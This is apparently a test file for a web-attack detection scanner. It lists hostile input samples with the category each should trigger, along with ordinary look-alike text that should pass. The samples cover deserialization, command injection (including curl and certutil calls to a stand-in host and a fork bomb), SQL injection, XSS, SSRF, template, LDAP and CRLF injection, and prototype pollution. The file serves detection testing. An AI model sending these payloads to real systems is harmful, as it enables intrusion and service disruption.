"""Attack forms added after 1.3.0, each next to ordinary text that resembles it."""
import time

import pytest

from sentineld import Severity, scan_payload, scan_request


def found(value, minimum=Severity.MEDIUM):
    return {(f.category, f.technique) for f in scan_payload(value) if f.severity >= minimum}


@pytest.mark.parametrize("value, category, technique", [
    ('data=O:4:"Shop":1:{s:4:"path";s:3:"x.y";}', "deser", "php_object"),
    ("state=rO0ABXNyABFqYXZhLnV0aWwu", "deser", "java_object"),
    ("org.example.InvokerTransformer", "deser", "java_object"),
    ("org.apache.commons.collections4.functors.ForClosure", "deser", "java_object"),
    ("class.module.classLoader.defaultAssertionStatus", "deser", "java_class"),
    ('{"run":"_$$ND_FUNC$$_function(){}"}', "deser", "node_function"),
    ("/api?__proto__[admin]=1", "proto", "prototype_pollution"),
    ("/api?a[constructor][prototype][admin]=1", "proto", "prototype_pollution"),
    ('{"__proto__": {"admin": true}}', "proto", "prototype_pollution"),
    ("host=x w'h'oami", "cmdi", "split_command"),
    ('q=c""url http://a.example', "cmdi", "split_command"),
    (r"q=wh\oami", "cmdi", "split_command"),
    ("file=/???/??t", "cmdi", "shell_glob"),
    ("cat /e*/hostname", "cmdi", "shell_glob"),
    ("a=<(curl http://a.example)", "cmdi", "shell_construct"),
    ("x(){ x|x& };x", "cmdi", "shell_construct"),
    ("q=for /f %i in ('dir') do echo %i", "cmdi", "windows_command"),
    ("certutil -urlcache -f http://a.example/a a", "cmdi", "windows_command"),
    ('Content-Disposition: form-data; name="f"; filename="photo.php.jpg"', "cmdi", "script_upload"),
    ("id=1' and email like email--", "sqli", "blind_condition"),
    ("id=1' or json_valid(id)--", "sqli", "blind_condition"),
    ("id=lo_import('/tmp/a')", "sqli", "server_functions"),
    ("<x:script xmlns:x='a'>", "xss", "script_tag"),
    ("q=%2BADw-script%2BAD4-", "xss", "script_tag"),
    ('q=window["alert"](1)', "xss", "indirect_call"),
    ("q=[].map.call`${alert}1`", "xss", "indirect_call"),
    ('<meta http-equiv="refresh" content="0;url=//a.example">', "xss", "html_injection"),
    ("/.kube/config", "traversal", "private_file"),
    ("/old/site.sql.gz", "traversal", "private_file"),
    ("/view?page=http://192.0.2.7/a.php", "traversal", "remote_include"),
    ("u=http://host.docker.internal:2375/", "ssrf", "internal_name"),
    ("n=@{[system 'id']}", "ssti", "template_expr"),
    ("u=ali)(|(uid=*", "ldap", "filter_injection"),
    ("q=a%0d%0aGET /admin HTTP/1.1", "crlf", "protocol_injection"),
    ("to=a%0d%0aRCPT TO:<b@example.com>", "crlf", "protocol_injection"),
])
def test_attack(value, category, technique):
    assert (category, technique) in found(value)


@pytest.mark.parametrize("value", [
    "rock'n'roll at the 'cat' cafe",
    "Türkiye’nin en iyi ‘kafe’ ve ‘bar’ listesi",
    "«Merhaba» dedi, ‹sonra› gitti",
    "I like it, and you like tea",
    "if the file does exist we echo it",
    "for 5% in (cash) discounts",
    "Is it /home/a or /home/b?",
    "why??/because",
    "class loader and prototype chain, explained",
    "const o = { constructor: Foo, prototype: null }",
    "Our base price is 10; meta description is empty",
    "window[key](value)",
    "see ~/.ssh/config or .vscode/settings.json for details",
    "/docs/sql/intro",
    "/files/report.pdf?from=http://192.0.2.7/report.pdf",
    'filename="phpinfo-notes.txt"',
    "Total: 15::30",
    "invoke the expression later",
    "o:12, x:4",
])
def test_ordinary_text(value):
    assert found(value) == set()


def test_split_words_that_are_no_command_are_left_alone():
    assert not any(t == "split_command" for _, t in found("d'a'n o''clock \"a\"b", Severity.INFO))


def test_upload_is_seen_in_a_request_body():
    body = '--b\r\nContent-Disposition: form-data; name="f"; filename="a.phtml"\r\n\r\nhi\r\n--b--'
    assert "script_upload" in {f.technique for f in scan_request("POST", "/upload", {}, body)}


@pytest.mark.parametrize("unit", [
    "a'b'", "a''", "w\\", "a$@", "/??/", "cat /a", "/a/", "a/", "a.sql", "=a/", "<(cat ", "{cat,a", "a(){a|", "a(){",
    "for %a in ", "if exist a ", "powershell a ", 'filename="a', 'filename="a.php ', "=http://192.0.2.7/a.", "' and a ",
    "' and a like ", "’ or ", "=a)&(", "<a:script", "adw-", "<meta ", "<style>", "[](", "!![]", "window[", "@{[a",
    "iif( ", "\nget a ", "\na ", 'o:1:"a', "=ro0ab", "__proto__", "?__proto__", "constructor.prototype",
])
def test_hostile_input_cannot_stall_the_new_signatures(unit):
    start = time.perf_counter()
    scan_payload(unit * (100_000 // len(unit)))
    assert time.perf_counter() - start < 2
